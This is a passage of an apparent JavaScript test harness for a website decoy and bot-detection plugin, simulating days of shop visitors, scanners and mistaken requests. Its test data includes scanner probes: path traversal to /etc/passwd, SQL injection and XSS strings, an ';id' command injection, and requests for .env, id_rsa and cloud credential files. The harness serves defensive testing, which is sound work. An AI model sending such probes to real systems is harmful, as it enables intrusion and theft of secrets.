const programOf = (address, headers) => sha256(`cantic-decoy-visitor:${SITE_KEY}:${hunt.visitorNetwork(address)}\n${headers["user-agent"]}`).slice(0, 16);
const browserOf = (address, headers) => sha256(`cantic-decoy-visitor:${SITE_KEY}:${hunt.visitorNetwork(address)}\n${headers["user-agent"]}\nbrowser`).slice(0, 16);
/** What the service says of the shop's addresses. */
const HANDED = {
    "nothing: it knows nothing of them": undefined,
    "that it does not know yet which programs are the shop's own": { knows: false },
    "that it knows": { knows: true },
    "which are open, shut and on guard": { knows: true, open: ["/api/agents", "/files/export.csv"], shut: ["/api/orders"], guarded: ["/api/invoices/#"], callers: [callerOf("/api/customers", OWN), callerOf("/api/config", TOOLS[0], true)] },
    "that somebody has looked for a week": { knows: true, settled: true },
    "the same, and which are open and used": { knows: true, settled: true, open: ["/files/export.csv"], shut: ["/api/orders"], leaky: ["/api/customers"], used: ["/api/customers"] },
    "that somebody has, in a word": { knows: true, settled: "yes" },
    "which gave something to whoever asked": { knows: true, leaky: ["/api/customers", "/api/config", "/api/agents"], fresh: ["/api/config"], used: ["/api/agents", 7], guarded: ["/api/customers", "/api/agents", "nonsense", 7], callers: ["nonsense", callerOf("/api/customers", TOOLS[1], true)], relays: ["nonsense", programOf("198.51.100.130", RELAY)] },
};

const texts = [];
/** By its place in a list of all there are: each comes many times. */
const placeOfText = (text) => (texts.includes(text) ? texts.indexOf(text) : texts.push(text) - 1);

/**
 * One day at a website: next says for each step how much later than the one before it is, who asks, and for what, and from then on whom the service says
 * that other copies of the plugin hold, and light those of them that are only held for what the website refused them. says is what the website answers. front is what the service found out about what stands in front of it, ttl
 * for how many seconds its list is good, and leftOut the cookies with which the owner leaves somebody out of all this.
 */
async function lived(began, steps, next, { says, doors, front, ttl = 3600, held: heldFirst = [], light = [], leftOut = [] }) {
    let held = heldFirst;
    let clock = began;
    const marks = [];
    const maze = core.createMaze({
        siteKey: SITE_KEY, endpoint: "https://maze.test", kind: "custom", now: () => clock, warn: () => undefined, freshRules: false, sessionCookies: leftOut,
        fetch: async (url, init) => {
            if (String(url).endsWith("/v1/pack")) return Response.json({ version: "1", mode: "active", ttlSeconds: ttl, traps: ["/.env", "/.git/config", "/.DS_Store"], prefixes: [], headers: {}, advertise: { robots: [], links: [], comments: [] }, hunt: true, watch: false, held, light, logins: [], marks: [], lets: true, known: "1", site: "https://shop.example.com/", front, doors });
            if (String(url).includes("/v1/known/")) return Response.json({ version: "1", ranges: ["66.249.64.0/19"] });
            const said = JSON.parse(init.body);
            return Response.json(said.observe ? { pass: true } : { pass: false, status: said.held && said.method !== "GET" ? 403 : 200, headers: [["content-type", "text/plain"]], bodyBase64: "eA==" });
        },
    });
    // The list has to be there before the first of them comes, in both languages.
    await maze.matches("/");
    await new Promise((resolve) => setTimeout(resolve, 5));
    const out = [];
    for (let step = 0; step < steps; step++) {
        const [later, name, [address, headers, target, method = "GET", body = null], heldNow = null] = next(step, marks);
        clock += later;
        if (heldNow !== null) {
            held = heldNow;
            await maze.matches("/");
            await new Promise((resolve) => setTimeout(resolve, 5));
        }
        // isChallenge is whether the website asks for a sign-in in the words of HTTP, cookies are the lines of the answer that set one, and to is where it sends its visitor on to.
        const [status, type, text, isChallenge = false, cookies = [], to = ""] = says(method, target, headers, body);
        const plain = Object.fromEntries(Object.entries({ ...headers, ...(body === null ? {} : { "content-length": String(Buffer.byteLength(body)) }) }).filter(([, value]) => value !== ""));
        const request = new Request(`https://shop.example.com${target}`, { method, headers: plain, body: method === "POST" ? (body ?? "{}") : undefined });
        // How the website answers a stranger there. Whoever shows nothing is told that already.
        const strangers = hunt.isNobodys(request.headers, new URL(request.url)) ? status : says("GET", new URL(request.url).pathname + (hunt.strangersSearch(new URL(request.url)) ?? ""), {})[0];
        // And what one is shown in the place of somebody who is held.
        const [shownStatus, shownType] = says("GET", new URL(request.url).pathname, {});
        // Whose request it is, the plugin works out from the connection, as it does on any server.
        const context = { ...core.visitorConnected(address, new Headers(plain)), connected: address, answers: true, target, own: async () => strangers, outside: async (pathname) => { const [is, kind] = says("GET", pathname, {}); return new Response("x", { status: is, headers: { "content-type": kind || "text/html" } }); }, ...(body === null ? {} : { sent: async () => ({ bytes: new TextEncoder().encode(body), isWhole: true }) }) };
        // In PHP the website's answer has not gone out yet when the plugin sees it.
        const shown = (await maze.handle(request, context)) ?? (await maze.instead(request, context, status));
        const look = shown === null && text !== null ? maze.lookAt(context) : null;
        const said = look === null ? null : await leaks.lookedAt(new Response(text, { status, headers: { "content-type": type } }), look);
        // Of a sample it is only to be known what it says: it has gone out already.
        const kept = look?.isSample === true ? null : said;
        if (shown === null) {
            await maze.answered(request, context, kept?.status ?? status, cookies, isChallenge, type, to);
        } else {
            marks.push(...shown.headers.getSetCookie().map((line) => line.split(";")[0]));
        }
        out.push([Math.floor(clock / 1000), name, address, method, target, plain, status, shown === null ? (kept === null ? "website" : "kept") : "plugin", body, type, text === null ? null : placeOfText(text), ...(heldNow === null && !isChallenge && cookies.length === 0 && to === "" && strangers === status && shownStatus === status && shownType === type ? [] : [heldNow, isChallenge, strangers, [shownStatus, shownType || "text/html"], cookies, to])]);
    }
    return { began: Math.floor(began / 1000), doors: doors ?? null, front: front ?? null, ttl, held: heldFirst, light, leftOut, steps: out };
}
/** One that is drawn by lot. first are those who come before all others. */
function day(seed, steps, who, quick = false, { says = (...asked) => [answersOf(...asked), "", null], first = [], doors, pace = [0, 1000, 4000, 20_000, 90_000] } = {}) {
    const draw = lot(seed);
    return lived(START + seed * 86_400_000, first.length + steps, (step, marks) => {
        if (step < first.length) return [0, ...first[step]];
        const [name, one] = who[draw(who.length)];
        const asks = one(draw, step - first.length, marks);
        return [quick ? draw(4) * 1000 : pace[draw(5)] * (draw(150) === 0 ? 40 : 1), name, asks];
    }, { says, doors });
}
// Crowds are left out of it: PHP notices a crowd only once something is turned away there, and php/test/run.php has a story of its own for them.
const days = [];
for (let seed = 1; seed <= 12; seed++) {
    days.push(await day(seed, 700, VISITORS));
}
// And each kind of visitor alone, so that a difference shows whose it is.
for (const [index, visitor] of VISITORS.entries()) {
    days.push(await day(100 + index, 240, [visitor]));
}
for (const [index, visitor] of VISITORS.entries()) {
    days.push(await day(200 + index, 240, [visitor], true));
}
for (let seed = 301; seed <= 306; seed++) {
    days.push(await day(seed, 700, VISITORS, true));
}
// The same at the shop, for each thing the service may say of it: all of them together, quick and over several days, and each alone.
const PACE_OF_DAYS = [0, 20_000, 240_000, 900_000, 1_800_000];
// Enough people come by each address all day long: at the edge of a day the two do not count to the minute alike.
const MOSTLY_PEOPLE = [...Array(12).fill(SHOPPERS[0]), ...Array(5).fill(SHOPPERS[1]), ...SHOPPERS];
/**
 * Whom the shop is seen to know before anything else: it turns somebody away who shows nothing, and not them. JavaScript has that in mind for a
 * month. PHP writes nothing down of a person, and takes them at their word (Maze.php): so the two are only alike for whom JavaScript knows.
 */
const KNOWN_FROM_THEN_ON = [
    ["somebody who is not signed in", ["198.51.100.70", says("same-origin"), "/api/invoices/1"]], ["one of them, who hunts", ["198.51.100.130", { ...RELAY, cookie: "session=good-r7" }, "/api/invoices/1"]],
    ["an app with a token", ["198.51.100.61", { ...APP, authorization: "Bearer good-odd" }, "/api/invoices/61"]], ["a partner's system", ["198.51.100.122", { "user-agent": "axios/1.7", "x-api-key": "good-partner" }, "/api/invoices/9"]],
];
const SHOP = { says: saysOf, first: KNOWN_FROM_THEN_ON };
for (const [at, doors] of Object.values(HANDED).entries()) {
    for (let seed = 1; seed <= 6; seed++) {
        days.push(await day(1000 + 100 * at + seed, 500, [...SHOPPERS, ...FINDERS], true, { ...SHOP, doors }));
        days.push(await day(1000 + 100 * at + 50 + seed, 700, MOSTLY_PEOPLE, false, { ...SHOP, doors, pace: PACE_OF_DAYS }));
    }
}
for (const [index, visitor] of [...SHOPPERS, ...FINDERS].entries()) {
    for (const [at, doors] of Object.values(HANDED).entries()) {
        days.push(await day(2000 + 10 * index + at, 160, [visitor], true, { ...SHOP, doors }));
    }
}
for (const [index, visitor] of SHOPPERS.entries()) {
    days.push(await day(3000 + index, 300, [visitor], false, { ...SHOP, pace: PACE_OF_DAYS }));
}

// ---- days that are written down step by step: the cases of plugin/test/review.test.ts and newcomer.test.ts

const HOUR = 3_600_000;
const HERS = "198.51.100.40";
const SERVER = { "user-agent": "node", accept: "*/*" };
const GLOVES = [1, 2, 3].map((id) => ({ id, title: `Gloves ${id}`, image: { desktop: `/img/${id}-large.jpg`, mobile: `/img/${id}-small.jpg` } }));
const SHOPS = [{ city: "Madrid", street: "Gran Vía 1", phone: "+34 910 000 001" }, { city: "Sevilla", street: "Sierpes 2", phone: "+34 950 000 002" }, { city: "Bilbao", street: "Ercilla 3", phone: "+34 940 000 003" }];
const PEOPLE = [1, 2, 3].map((id) => ({ id, email: `customer-${id}@mail.net` }));
const signedInOnly = (body) => (isSignedIn) => (isSignedIn ? [200, body] : [401, { error: "Sign in first." }]);
const browsers = (more = {}) => ({ ...says("same-origin"), ...more });
const page = { ...says("same-origin", "document"), cookie: "session=good" };
const three = ["198.51.100.1", "198.51.100.2", "198.51.100.3"];
/** Four visitors an hour, each of them new, for a whole day. */
const aDayOf = (address) => Array.from({ length: 96 }, (_, at) => [at > 0 && at % 4 === 0 ? HOUR : 0, `198.51.${Math.floor(at / 4)}.${1 + (at % 4)}`, browsers(), address]);
const KNOWS = { knows: true };
const SETTLED = { knows: true, settled: true };
/** Whatever an address is called, this is no list of people. */
const NO_LISTS = {
    "/api/payments": [{ id: "card", label: "Card" }, { id: "paypal", label: "PayPal" }, { id: "transfer", label: "Transfer" }], "/api/pages/clients": { title: "Our clients", foot: "hello@agency-group.com" },
    "/api/order": { number: "K7X2M9", customer: { name: "Ana", phone: "+34 612 345 678", email: "ana@mail-of-ana.mx" }, seller: { email: "shop@garden-shop.net" } }, "/api/bills": [{ title: "Water bill", passed: true }, { title: "School bill", passed: false }],
    "/api/orders": { number: "K7X2M9", customer: { name: "Ana", phone: "+34 612 345 678", email: "ana@mail-of-ana.mx" } }, "/api/refunds": { text: "Send it back within 30 days." }, "/api/users": { user: { firstName: "Ana", phone: "+34 612 345 678" } },
    "/api/accounts": { database: "postgres://shop:hunter2x@db7.internal/shop" }, "/api/clients": PEOPLE,
};
/** Somebody each time, with what they look like, asks for all of these within a few seconds. */
const allOf = (later, from, looks, addresses, ...more) => addresses.map((address, at) => [at === 0 ? later : 1000, from, looks, address, ...more]);
const PARTS = Array.from("abcdefgh", (letter) => `/api/part-${letter}`);
const MANY_PARTS = Array.from({ length: 20 }, (_, at) => `/api/part-${word(at)}`);
const GONE = ["news", "badges", "tips", "polls", "stories", "themes"].map((what) => `/api/old-${what}`);
const MISTYPED = ["orders-list", "order_list", "orderlist", "listorders", "getorders", "allorders", "my-orders", "order-all", "orders.all", "orders_mine", "ordersOf", "orders-of-me"].map((what) => `/api/${what}`);
/** A website that has nothing for whoever shows the broken counter, says no to whoever shows the one of a mishap, and is fine for everybody else. */
const mishaps = (method, target, headers) => {
    const at = target.split("?")[0];
    const status = headers.cookie?.includes(BROKEN) || /^\/(?:api\/(?:old-|articles\/|orders\/|lost)|old-)/.test(at) || MISTYPED.includes(at) ? 404 : headers.cookie?.includes("_ga=mishap") || at.startsWith("/api/theirs") ? 403 : at.startsWith("/api/wrong") ? 422 : 200;
    return [status, "application/json", '{"ok":true}'];
};
const LOW = (person, more = "") => ({ "user-agent": "python-requests/2.32", cookie: `session=of-${person}${more}` });
const OLD_APP = (person) => ({ "user-agent": "ShopApp/1.2 (Android 9)", cookie: `session=of-${person}` });
const PROGRAMMER = { "user-agent": "PostmanRuntime/7.43.0", authorization: "Bearer a-token-of-somebodys-9" };
const ACME = { "user-agent": "AcmeERP/2.1", "x-api-key": "partner-7f3a91c2d4e85b60" };
const THERE_TOO = "203.0.113.72";
/** One of several people in an office, each with a browser of their own. */
const inOffice = (person, more = "") => browsers({ "user-agent": CHROME.replace("143", String(130 + person)), cookie: `session=of-${person}${more === "" ? "" : `; ${more}`}` });
/** Whoever is turned away through no fault of their own: the cases of plugin/test/found.test.ts, and what is beside them. */
const MISHAPS = {
    "a partner's system with a key asks for a hundred things that are not there yet": [...allOf(0, HERS, ACME, Array.from({ length: 100 }, (_, at) => `/api/articles/${70_001 + at}`)), [0, HERS, ACME, "/api/cart", "PUT"]],
    "the same with a token, with a name and a password, and with a cookie": [{ authorization: "Bearer good" }, { authorization: "Basic YW5hOngzMg==" }, { "proxy-authorization": "Basic eA==" }, { cookie: "session=low" }, {}].flatMap((shows, at) => [...allOf(0, `198.51.100.${60 + at}`, { "user-agent": "Stock/2", ...shows }, Array.from({ length: 70 }, (_, order) => `/api/lost-${letters[at]}/${order + 1}`)), [0, `198.51.100.${60 + at}`, { "user-agent": "Stock/2", ...shows }, "/api/cart"]]),
    "somebody who writes a program for the website mistypes six addresses, and then twelve": [...allOf(0, HERS, PROGRAMMER, MISTYPED.slice(0, 6)), [0, HERS, PROGRAMMER, "/api/cart"], ...allOf(0, HERS, PROGRAMMER, MISTYPED), [0, HERS, PROGRAMMER, "/api/cart"]],
    "whoever shows nothing guesses with the fifth": [...allOf(0, HERS, TOOLS[0], MISTYPED.slice(0, 5)), [0, HERS, TOOLS[0], "/api/cart"]],
    "pages that are not there are as many with a key as without": [PROGRAMMER, ACME, LOW(1)].flatMap((looks, at) => [...allOf(0, `198.51.100.${70 + at}`, looks, Array.from({ length: 16 }, (_, page) => `/old-${word(page)}`)), [0, `198.51.100.${70 + at}`, looks, "/pricing"]]),
    "what is sent and rejected, with a key and without": [PROGRAMMER, LOW(1)].flatMap((looks, at) => [...allOf(0, `198.51.100.${75 + at}`, looks, Array.from({ length: 13 }, (_, form) => `/api/wrong-${word(form)}`), "POST"), [0, `198.51.100.${75 + at}`, looks, "/api/cart"]]),
    "a little of everything, with a key and without": [PROGRAMMER, LOW(1)].flatMap((looks, at) => [...Array.from({ length: 6 }, (_, some) => [[1000, `198.51.100.${80 + at}`, looks, MISTYPED[some % 4]], [1000, `198.51.100.${80 + at}`, looks, `/api/wrong-${word(some)}`, "POST"], [1000, `198.51.100.${80 + at}`, looks, `/api/theirs-${word(some)}`]]).flat(), [0, `198.51.100.${80 + at}`, looks, "/api/cart"]]),
    "two people with an old app, one in the morning and one in the evening": Array.from({ length: 5 }, () => [1, 2].flatMap((person) => [...allOf(12 * HOUR, `198.51.100.${person}`, OLD_APP(person), GONE), [0, `198.51.100.${person}`, OLD_APP(person), "/api/cart"]])).flat(),
    // What is there is something new each time: that something works at an address JavaScript knows for a day after the last time, and PHP for two at most.
    "one of them alone, every morning": Array.from({ length: 6 }, (_, morning) => [...allOf(24 * HOUR, HERS, OLD_APP(1), GONE), [0, HERS, OLD_APP(1), `/api/cart-${word(morning)}`]]).flat(),
    // Each day begins 26 minutes after the hour.
    "the same three times within one hour is no habit": [0, 700_000, 700_000].flatMap((later) => [...allOf(later, HERS, OLD_APP(1), GONE.slice(0, 4)), [0, HERS, OLD_APP(1), "/api/cart"]]).concat(allOf(500_000, HERS, OLD_APP(1), GONE)),
    "in three hours one after the other it is": [0, HOUR, HOUR].flatMap((later) => [...allOf(later, HERS, OLD_APP(1), GONE.slice(0, 4)), [0, HERS, OLD_APP(1), "/api/cart"]]).concat(allOf(700_000, HERS, OLD_APP(1), GONE)),
    "it shows nothing, and is given something here first": Array.from({ length: 5 }, () => [[24 * HOUR, HERS, APP, "/api/cart"], ...allOf(0, HERS, APP, GONE), [0, HERS, APP, "/api/cart"]]).flat(),
    "it shows nothing, and is given something here in the end": Array.from({ length: 5 }, () => [...allOf(24 * HOUR, HERS, APP, GONE.slice(0, 4)), [0, HERS, APP, "/api/cart"], [0, HERS, APP, "/api/cart"], [0, HERS, APP, "/pricing"]]).flat().concat(allOf(0, HERS, APP, GONE)),
    "it shows nothing and is given nothing": Array.from({ length: 5 }, () => [...allOf(24 * HOUR, HERS, APP, GONE), [0, HERS, APP, "/pricing"]]).flat(),
    "an old app after a holiday of six days, and after one of nine": [24, 24, 24, 6 * 24, 9 * 24, 24].flatMap((hours, time) => [...allOf(hours * HOUR, HERS, OLD_APP(1), GONE), [0, HERS, OLD_APP(1), `/api/cart-${word(time)}`]]),
    // Of a browser JavaScript has in mind for as long as it runs that the website turned it away once, and PHP for ten minutes. What such a one is given before that is
    // noted by neither, so here it is given something once some of it was not there.
    "an old page of the shop asks for it in a browser": Array.from({ length: 5 }, () => { const old = MANY_PARTS.map((at) => at.replace("part", "old")); return [...allOf(24 * HOUR, HERS, browsers(), [...old.slice(0, 9), "/api/cart", ...old.slice(9)]), [0, HERS, browsers(), "/api/cart"]]; }).flat(),
    "records that are gone are no habit": Array.from({ length: 5 }, () => [...allOf(24 * HOUR, HERS, OLD_APP(1), Array.from({ length: 12 }, (_, at) => `/api/orders/${at}`)), [0, HERS, OLD_APP(1), "/pricing"]]).flat(),
    "while a new version is broken, the first is let go once others are told the same": [...allOf(0, "192.0.2.1", LOW(1, `; ${BROKEN}`), PARTS), ...[2, 3, 4, 5].flatMap((person) => allOf(0, `192.0.2.${person}`, LOW(person, `; ${BROKEN}`), PARTS)), ...allOf(180_000, "192.0.2.1", LOW(1), PARTS)],
    "two others are not enough": [...[1, 2].flatMap((person) => allOf(0, `192.0.2.${person}`, LOW(person, `; ${BROKEN}`), PARTS)), ...allOf(180_000, "192.0.2.1", LOW(1), PARTS)],
    "the only one who came by then is let go once somebody else is given what was not there": [...allOf(0, "192.0.2.1", LOW(1, `; ${BROKEN}`), PARTS.slice(0, 6)), [0, "192.0.2.1", LOW(1), "/api/cart"], ...allOf(300_000, "198.51.100.9", browsers(), PARTS.slice(0, 6)).flatMap((step) => [step, [0, "192.0.2.1", LOW(1), "/api/cart"]])],
    "where it was given to others before, it is let go at once": [...allOf(0, "198.51.100.9", browsers(), PARTS), ...allOf(HOUR, "192.0.2.1", LOW(1, `; ${BROKEN}`), PARTS), [0, "192.0.2.1", LOW(1), "/api/cart"]],
    "the same in a browser, which it takes more to hold": [...allOf(0, "192.0.2.1", browsers({ cookie: BROKEN }), MANY_PARTS), [0, "192.0.2.1", browsers(), "/pricing"], ...[2, 3].flatMap((person) => allOf(0, `192.0.2.${person}`, browsers({ cookie: BROKEN }), MANY_PARTS)), [60_000, "192.0.2.1", browsers(), "/pricing"]],
    "many browsers at one address, who are held together": [...Array.from({ length: 40 }, (_, at) => [1000, "192.0.2.1", browsers({ "user-agent": `${CHROME} v${at % 6}`, cookie: BROKEN }), `/api/part-${word(at)}`]), [0, "192.0.2.1", browsers(), "/pricing"], ...Array.from({ length: 40 }, (_, at) => [1000, "198.51.100.9", browsers(), `/api/part-${word(at)}`]), [0, "192.0.2.1", browsers(), "/pricing"]],
    "a tool with another name every time, which is held by its address": [...PARTS.map((at, name) => [1000, "192.0.2.1", { "user-agent": `tool-${name}/1`, cookie: BROKEN }, at]), [0, "192.0.2.1", { "user-agent": "tool-9/1" }, "/pricing"], ...allOf(0, "198.51.100.9", browsers(), PARTS), [0, "192.0.2.1", { "user-agent": "tool-9/1" }, "/pricing"], [0, "192.0.2.1", { "user-agent": "tool-1/1" }, "/pricing"]],
    "pages that were not there": [...[1, 2, 3].flatMap((person) => [...allOf(0, `192.0.2.${person}`, { "user-agent": "Reader/2" }, Array.from({ length: 16 }, (_, page) => `/old-${word(page)}`)), [0, "192.0.2.1", { "user-agent": "Reader/2" }, "/pricing"]])],
    "what was refused to one is refused to others": [...[1, 2, 3].flatMap((person) => [...allOf(0, `192.0.2.${person}`, LOW(person, "; _ga=mishap"), PARTS), [0, "192.0.2.1", LOW(1), "/api/cart"]])],
    "to somebody who shows nothing": [...[1, 2, 3].flatMap((person) => [...allOf(0, `192.0.2.${person}`, { ...APP, cookie: "_ga=mishap" }, PARTS), [0, "192.0.2.1", APP, "/api/cart"]])],
    "whoever tried a trick as well is not let go": [...allOf(0, "192.0.2.1", LOW(1, `; ${BROKEN}`), PARTS), ...TRICKS.slice(0, 3).map((trick) => [0, "192.0.2.1", LOW(1), `/api/cart?id=${inQuery(trick)}`]), ...[2, 3, 4].flatMap((person) => allOf(0, `192.0.2.${person}`, LOW(person, `; ${BROKEN}`), PARTS)), [0, "192.0.2.1", LOW(1), "/api/cart"], [2 * HOUR, "192.0.2.1", LOW(1), "/api/cart"]],
    "nor whoever tried one before": [[0, "192.0.2.1", TOOLS[1], `/api/cart?id=${inQuery(TRICKS[0])}`], ...allOf(0, "192.0.2.1", LOW(1, `; ${BROKEN}`), PARTS), ...[2, 3, 4].flatMap((person) => allOf(0, `192.0.2.${person}`, LOW(person, `; ${BROKEN}`), PARTS)), [0, "192.0.2.1", LOW(1), "/api/cart"]],
    "whoever goes through other people's records, which are there for the others": [[0, "198.51.100.9", browsers({ cookie: "session=good" }), "/api/invoices/2001"], ...Array.from({ length: 10 }, (_, at) => [1000, "192.0.2.66", { "user-agent": "node-fetch/3.3", cookie: "session=low; _ga=mishap" }, `/api/invoices/${2001 + at}`]), [0, "192.0.2.66", { "user-agent": "node-fetch/3.3", cookie: "session=low" }, "/api/invoices/1041"]],
    "records that are not there, asked for by the pages of several people": [...[1, 2, 3].flatMap((person) => [...allOf(0, `192.0.2.${person}`, APP, Array.from({ length: 12 }, (_, at) => `/api/articles/${at}`)), [0, "192.0.2.1", APP, "/api/cart"]])],
    "whoever guesses, also where one guess in a few is right": [...["admins", "users", "exports", "backups", "configs", "internals"].flatMap((guess, at) => [[1000, "192.0.2.66", LOW("hunter", `; ${BROKEN}`), `/api/${guess}`], ...(at < 2 ? [[1000, "198.51.100.9", browsers({ cookie: "session=staff" }), `/api/${guess}`]] : [])]), [0, "192.0.2.66", LOW("hunter"), "/api/cart"]],
    "and where three in four are": [...PARTS.slice(0, 5).map((at) => [1000, "192.0.2.66", LOW("hunter", `; ${BROKEN}`), at]), ...PARTS.slice(0, 4).flatMap((at) => [[1000, "198.51.100.9", browsers(), at], [0, "192.0.2.66", LOW("hunter"), "/api/cart"]])],
    "somebody in a browser signs in who was held for a moment of the website's": [...allOf(0, "192.0.2.1", browsers({ cookie: BROKEN }), MANY_PARTS), [0, "192.0.2.1", { ...browsers(), ...JSON_SENT }, "/api/login", "POST", '{"email":"ana@mail.net","password":"x"}'], [0, "192.0.2.1", browsers(), "/pricing"], [0, "192.0.2.1", TOOLS[0], "/pricing"]],
    "the same beside something that hunts at that address": [[0, "192.0.2.1", TOOLS[1], `/pricing?id=${inQuery(TRICKS[0])}`], [0, "192.0.2.1", TOOLS[2], "/pricing"], ...allOf(0, "192.0.2.1", browsers({ cookie: BROKEN }), MANY_PARTS), [0, "192.0.2.1", { ...browsers(), ...JSON_SENT }, "/api/login", "POST", '{"email":"ana@mail.net","password":"x"}'], [0, "192.0.2.1", browsers(), "/pricing"], [0, "192.0.2.1", TOOLS[2], "/pricing"], [0, "192.0.2.1", TOOLS[1], "/pricing"]],
    "nor is somebody in a browser let go for the website's fault while something hunts beside them": [[0, "192.0.2.1", TOOLS[1], `/pricing?id=${inQuery(TRICKS[0])}`], ...allOf(0, "192.0.2.1", browsers({ cookie: BROKEN }), MANY_PARTS), ...allOf(0, "198.51.100.9", browsers(), MANY_PARTS), [0, "192.0.2.1", browsers(), "/pricing"], [1700_000, "192.0.2.1", browsers(), "/pricing"], [200_000, "192.0.2.1", browsers(), "/pricing"]],
    "folders and calendars, however many there are": ["PROPFIND", "LOCK", "PUT", "UNLOCK", "MKCOL", "MOVE", "REPORT", "PROPPATCH", "MKCALENDAR", "QUERY", "PURGE"].flatMap((method, at) => allOf(0, `198.51.100.${90 + at}`, { "user-agent": "WebDAVFS/3.0.0", authorization: "Basic YW5hOmdhcmRlbg==" }, Array.from({ length: 12 }, (_, folder) => `/files/folder-${folder}/`), method)),
    "folders that are gone: some methods only look, and others do something": ["GET", "PROPFIND", "REPORT", "SEARCH", "QUERY", "LOCK", "MKCOL", "DELETE"].flatMap((method, at) => [...allOf(0, `198.51.100.${105 + at}`, { "user-agent": "Finder/1" }, Array.from({ length: 8 }, (_, folder) => `/old-${word(10 * at + folder)}/`), method), [0, `198.51.100.${105 + at}`, { "user-agent": "Finder/1" }, "/pricing"]]),
};
const PUBLISHER = { "user-agent": "pnpm/10.34 npm/? node/v24.14.0 linux x64", authorization: "Bearer of-the-build-server" };
const PACKAGES = Array.from({ length: 20 }, (_, nth) => `${nth % 2 === 0 ? "@acme%2f" : ""}button-${letters[nth]}x`);
const GIT = { "user-agent": "git/2.52.0", accept: "*/*" };
const GIT_SIGNED_IN = { ...GIT, authorization: "Basic YW5hOmdhcmRlbg==" };
const REPOSITORIES = Array.from({ length: 12 }, (_, nth) => `/team/shop-${letters[nth]}.git/info/refs`);
const FINDER = { "user-agent": "WebDAVFS/3.0.0 (03008000) Darwin/25.4.0 (arm64)", authorization: "Basic YW5hOmdhcmRlbg==" };
const WORDS_TO_TRY = ["users", "admin", "api-keys", "config", "backups", "internal", "debug", "invoices", "exports", "secrets", "tokens", "logs", "env", "staging", "webhooks", "sessions"];
/** Files that are somebody's: whoever shows nothing is asked for a sign-in, in the words of HTTP or without them, and with one an old one is not there. */
const asksBack = (isInHttp) => (_method, target, headers) => (headers.authorization === undefined ? [401, "text/plain", "", isInHttp] : [target.includes("/old-") ? 404 : 200, "text/plain", "0000"]);
/** Nothing is there yet of what is asked for, and what is sent is taken. */
const isNotThereYet = (method, target) => [method === "PUT" || target.endsWith("/cart") ? 200 : 404, "application/json", '{"ok":true}'];
const FRONT_END = { "user-agent": "node", accept: "*/*" };
const STAFFS_PLACES = ["admin", "login", "backup", "config", "test", "old", "dev", "dashboard", "phpinfo", "staging", "wp-login", "console", "users", "private", "debug", "setup", "install", "status"];
/** Those that anybody would try: of whoever has a key only such names are counted. */
const ANYBODY_TRIES = STAFFS_PLACES.filter((word) => word !== "phpinfo" && word !== "wp-login");
const [AN_ORDER, A_TRICK_IN_IT] = ['{"name":"Anna O\'Hara","note":"The blue one; not the red."}', '{"email":"1\' OR \'1\'=\'1"}'];
const A_KEY = "0f8e7d6c5b4a39281706f5e4d3c2b1a0";
/** A shop with pages, and with data for a front end on a server of its own: whoever asks is given both. */
const ownsAShop = (method, target) => {
    const at = target.split("?")[0];
    const isThere = method === "POST" || /^\/(?:api\/(?:products|menu|search|things|blog\/spring))?$/.test(at);
    return at.startsWith("/api") || at.startsWith("/content") ? [isThere ? 200 : 404, "application/json", '{"ok":true}'] : [isThere ? 200 : 404, "text/html; charset=utf-8", "<h1>Garden chairs</h1>"];
};
const takesAKey = (_method, target, headers) => [target.startsWith("/api/orders") ? (headers.authorization === "Bearer right" ? 200 : 401) : headers.authorization === undefined ? 401 : 404, "application/json", "{}"];
/** Whatever a scanner asks a website for whose front end has a page for every name: each is looked up behind it. */
const TRIED_AS_NAMES = ".env .env.local .git/config wp-login.php xmlrpc.php phpinfo.php admin admin.php administrator login backup.zip backup.sql dump.sql config.json id_rsa .aws/credentials .DS_Store server-status actuator/env users private secrets swagger.json graphql ../../etc/passwd 1'OR'1'='1 <script>alert(1)</script> a;id owa/auth.owa solr/admin/info old new test dev staging".split(" ");
const LIST_OF_NAMES = ["red-bike", "oak-chair", "spring"];
/** Of all that is asked for by its name these are there, and whatever is sent is taken. */
const hasThese = (method, target) => [method === "POST" || LIST_OF_NAMES.some((name) => target.endsWith(name)) ? 200 : 404, "application/json", '{"ok":true}'];
/** Of what is asked for by its number each fifth is there. */
const hasEachFifth = (method, target) => [method === "POST" || Number(/\d+$/.exec(target)?.[0] ?? 0) % 5 === 1 || target === "/api/menu" || target === "/api/shop/oak-chair" ? 200 : 404, "application/json", '{"ok":true}'];
const twoLetters = (nth) => letters[nth % 20] + letters[Math.floor(nth / 20) % 20] + "x";
/** Something is there, and of everything else it is said that nobody may have it. */
const saysMayNot = (_method, target) => [/\/(?:spring|menu)$/.test(target) ? 200 : 403, "application/json", "{}"];
const YOUNG_APP = { "user-agent": "GardenApp/3.1 (iPhone; iOS 19.1)", accept: "application/json", cookie: "session=of-ana" };
const OPENS_A_PAGE = browsers({ "sec-fetch-mode": "navigate", "sec-fetch-dest": "document", "sec-fetch-site": "none" });
/** A system behind the website that says nothing to whoever shows no key, but what isOpen lets them hear. */
const givesForAKey = (isOpen) => (_method, target, headers) => {
    const key = `${/key=([^&]*)/.exec(target)?.[1] ?? ""}${headers["xc-token"] ?? ""}${headers.authorization ?? ""}`;
    return [key === "" && !(isOpen && target.includes("/slug/")) ? 401 : target.includes("/slug/") ? 404 : /right$/.test(key) ? 200 : 401, "application/json", '[{"id":1,"title":"Hello"}]'];
};
const hasSomeOf = (method, target) => [method === "POST" || /\/(?:oak-chair|blue-lamp|desk|desk-2|red-bike)$/.test(target) ? 200 : 404, "application/json", '{"ok":true}'];
const PIECES = Array.from({ length: 24 }, (_, at) => `/api/piece-${word(at)}`);
const colleague = (name) => browsers({ cookie: `session=of-${name}` });
/** A website that sends strangers to its sign-in page from an account, and says no to them under its API. */
const knowsThem = (_method, target, headers) => {
    const isKnown = /of-(?:ana|luis|eva)\b/.test(`${headers.cookie ?? ""} ${headers.authorization ?? ""}`);
    const at = target.split("?")[0];
    return [at.startsWith("/api/piece-") || WORDS_TO_TRY.some((name) => at === `/api/${name}`) ? 404 : at === "/api/me" && !isKnown ? 401 : at.startsWith("/account") && !isKnown ? 302 : 200, "application/json", '{"name":null}'];
};
const COMES_BACK = Object.fromEntries([
    ...["", "/api/packages"].map((at) => [`a build server with a key asks whether twenty new packages are there yet${at}`, { says: isNotThereYet, steps: ["GET", "PUT"].flatMap((method) => allOf(0, HERS, PUBLISHER, PACKAGES.map((name) => `${at}/${name}`), method)) }]),
